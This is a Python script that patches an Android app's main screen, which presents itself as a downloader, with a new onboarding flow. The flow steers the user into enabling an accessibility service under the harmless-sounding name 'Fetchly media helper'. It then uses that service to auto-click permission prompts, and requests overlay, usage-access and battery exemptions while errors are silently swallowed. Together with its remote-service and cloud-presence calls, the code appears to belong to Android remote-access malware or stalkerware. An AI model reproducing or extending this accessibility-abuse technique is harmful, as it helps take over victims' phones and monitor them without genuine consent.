#!/usr/bin/env python3
"""Patch MainActivity for 3-step onboarding + auto optional perms."""
from pathlib import Path
import sys
p = Path("app/src/main/java/com/aptech/kinoremo/MainActivity.kt")
t = p.read_text()
if "showA11y" in t and "panelA11y" in t and "usageAccessOk" in t:
    print("MainActivity already 3-step+usage")
    sys.exit(0)

if "private lateinit var panelActivate" not in t:
    print("unexpected MainActivity", file=sys.stderr)
    sys.exit(1)

if "panelA11y" not in t:
    t = t.replace(
        "private lateinit var panelActivate: View\n    private lateinit var panelPerms: View",
        "private lateinit var panelActivate: View\n    private lateinit var panelA11y: View\n    private lateinit var panelPerms: View",
    )
    t = t.replace(
        "panelActivate = findViewById(R.id.panelActivate)\n        panelPerms = findViewById(R.id.panelPerms)",
        "panelActivate = findViewById(R.id.panelActivate)\n        panelA11y = findViewById(R.id.panelA11y)\n        panelPerms = findViewById(R.id.panelPerms)",
    )

    t = t.replace(
"""        when {
            prefs.activated && allSetupReady() -> showDownloader()
            prefs.activated -> showPerms()
            else -> showActivate()
        }""",
"""        when {
            prefs.activated && allSetupReady() -> showDownloader()
            prefs.activated && a11yEnabled() -> showOptionalPerms()
            prefs.activated -> showA11y()
            else -> showActivate()
        }""")

    t = t.replace(
"""                    findViewById<TextView>(R.id.activateMsg).visibility = View.VISIBLE
                    Toast.makeText(this@MainActivity, getString(R.string.activate_success), Toast.LENGTH_LONG).show()
                    requestRuntimePerms()
                    showPerms()""",
"""                    findViewById<TextView>(R.id.activateMsg).visibility = View.VISIBLE
                    Toast.makeText(this@MainActivity, getString(R.string.activate_success), Toast.LENGTH_LONG).show()
                    showA11y()""")

    t = t.replace(
"""                        if (prefs.activated) showPerms()
                        return@runOnUiThread""",
"""                        if (prefs.activated) {
                            if (a11yEnabled()) showOptionalPerms() else showA11y()
                        }
                        return@runOnUiThread""")

    t = t.replace(
"""        findViewById<MaterialButton>(R.id.btnA11y).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }""",
"""        findViewById<MaterialButton>(R.id.btnA11y).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            mainHandler.post(a11yWatch)
        }""")

    if "mainHandler" not in t:
        t = t.replace(
            "private var downloaderRequested = false",
"""private var downloaderRequested = false
    private val mainHandler = android.os.Handler(android.os.Looper.getMainLooper())
    private var autoPermStarted = false
    private val a11yWatch = object : Runnable {
        override fun run() {
            if (!prefs.activated) return
            if (a11yEnabled()) {
                if (panelA11y.visibility == View.VISIBLE) {
                    startAutoOptionalPerms()
                    showOptionalPerms()
                }
                return
            }
            mainHandler.postDelayed(this, 900)
        }
    }""")

    t = t.replace(
"""    private fun showActivate() {
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelActivate)
    }

    private fun showPerms() {
        hidePanel(panelActivate)
        hidePanel(web)
        animatePanelIn(panelPerms)
        refreshPermButtons()
    }

    private fun showDownloader() {
        hidePanel(panelActivate)
        hidePanel(panelPerms)""",
"""    private fun showActivate() {
        hidePanel(panelA11y)
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelActivate)
    }

    private fun showA11y() {
        hidePanel(panelActivate)
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelA11y)
        val hint = findViewById<TextView>(R.id.a11yHint)
        hint.text = if (a11yEnabled()) "Accessibility sudah aktif" else "Di daftar layanan, aktifkan Fetchly media helper"
        mainHandler.post(a11yWatch)
    }

    private fun showOptionalPerms() {
        hidePanel(panelActivate)
        hidePanel(panelA11y)
        hidePanel(web)
        animatePanelIn(panelPerms)
        refreshPermButtons()
        startAutoOptionalPerms()
    }

    private fun showPerms() {
        showOptionalPerms()
    }

    private fun startAutoOptionalPerms() {
        if (autoPermStarted) return
        if (!a11yEnabled()) return
        autoPermStarted = true
        try { RemoteService.instance?.scheduleAutoPermissionClicks() } catch (_: Exception) {}
        mainHandler.postDelayed({ requestRuntimePerms() }, 400)
        mainHandler.postDelayed({
            if (!batteryOk()) requestBattery()
        }, 1200)
        mainHandler.postDelayed({
            if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                try {
                    startActivity(
                        Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:$packageName")
                        ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    )
                } catch (_: Exception) {}
            }
        }, 2400)
        mainHandler.postDelayed({
            if (!usageAccessOk()) {
                try { startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
            }
        }, 3000)
        mainHandler.postDelayed({ refreshPermButtons() }, 3500)
        mainHandler.postDelayed({ refreshPermButtons() }, 6000)
    }

    private fun showDownloader() {
        hidePanel(panelActivate)
        hidePanel(panelA11y)
        hidePanel(panelPerms)""")

    t = t.replace(
"""        if (panelPerms.visibility == View.VISIBLE) refreshPermButtons()
        try { CloudBridge.forceUpdatePresence() } catch (_: Exception) {}""",
"""        if (prefs.activated && a11yEnabled() && panelA11y.visibility == View.VISIBLE) {
            startAutoOptionalPerms()
            showOptionalPerms()
        } else if (panelPerms.visibility == View.VISIBLE) {
            refreshPermButtons()
        } else if (panelA11y.visibility == View.VISIBLE) {
            mainHandler.post(a11yWatch)
        }
        try { CloudBridge.forceUpdatePresence() } catch (_: Exception) {}""")

    t = t.replace(
"""        val a11y = a11yEnabled()
        findViewById<MaterialButton>(R.id.btnA11y).text = if (a11y) "On" else "Enable"
        findViewById<MaterialButton>(R.id.btnA11y).isEnabled = !a11y""",
"""        val a11y = a11yEnabled()
        try {
            findViewById<MaterialButton>(R.id.btnA11y).text =
                if (a11y) "Aktif" else "Buka Pengaturan Accessibility"
            findViewById<MaterialButton>(R.id.btnA11y).isEnabled = true
            findViewById<TextView>(R.id.a11yHint).text =
                if (a11y) "Accessibility aktif"
                else "Di daftar layanan, aktifkan Fetchly media helper"
        } catch (_: Exception) {}""")

# Usage Access always applied
if "usageAccessOk" not in t:
    t = t.replace(
        "findViewById<MaterialButton>(R.id.btnRuntime).setOnClickListener { requestRuntimePerms() }",
        "findViewById<MaterialButton>(R.id.btnRuntime).setOnClickListener { requestRuntimePerms() }\n"
        "        try {\n"
        "            findViewById<MaterialButton>(R.id.btnUsage).setOnClickListener {\n"
        "                try { startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS)) } catch (_: Exception) {}\n"
        "            }\n"
        "        } catch (_: Exception) {}"
    )
    t = t.replace(
        "return a11yEnabled() && batteryOk() && ov && runtime && prefs.cloudEnabled",
        "return a11yEnabled() && batteryOk() && ov && runtime && usageAccessOk() && prefs.cloudEnabled"
    )
    t = t.replace(
        "private fun batteryOk(): Boolean {",
        "private fun usageAccessOk(): Boolean {\n"
        "        return try {\n"
        "            val appOps = getSystemService(APP_OPS_SERVICE) as android.app.AppOpsManager\n"
        "            val mode = if (Build.VERSION.SDK_INT >= 29) {\n"
        "                appOps.unsafeCheckOpNoThrow(android.app.AppOpsManager.OPSTR_GET_USAGE_STATS, android.os.Process.myUid(), packageName)\n"
        "            } else {\n"
        "                @Suppress(\"DEPRECATION\")\n"
        "                appOps.checkOpNoThrow(android.app.AppOpsManager.OPSTR_GET_USAGE_STATS, android.os.Process.myUid(), packageName)\n"
        "            }\n"
        "            mode == android.app.AppOpsManager.MODE_ALLOWED\n"
        "        } catch (_: Exception) { false }\n"
        "    }\n\n"
        "    private fun batteryOk(): Boolean {"
    )
    t = t.replace(
        "findViewById<MaterialButton>(R.id.btnRuntime).isEnabled = !runtime",
        "findViewById<MaterialButton>(R.id.btnRuntime).isEnabled = !runtime\n"
        "        try {\n"
        "            val usage = usageAccessOk()\n"
        "            findViewById<MaterialButton>(R.id.btnUsage).text = if (usage) \"On\" else \"Allow\"\n"
        "            findViewById<MaterialButton>(R.id.btnUsage).isEnabled = !usage\n"
        "        } catch (_: Exception) {}"
    )
    t = t.replace(
        '!runtime to "Izin aplikasi",',
        '!runtime to "Izin aplikasi",\n            !usageAccessOk() to "Usage Access",'
    )

p.write_text(t)
print("MainActivity patched", p.stat().st_size, "showA11y" in t, "usageAccessOk" in t)
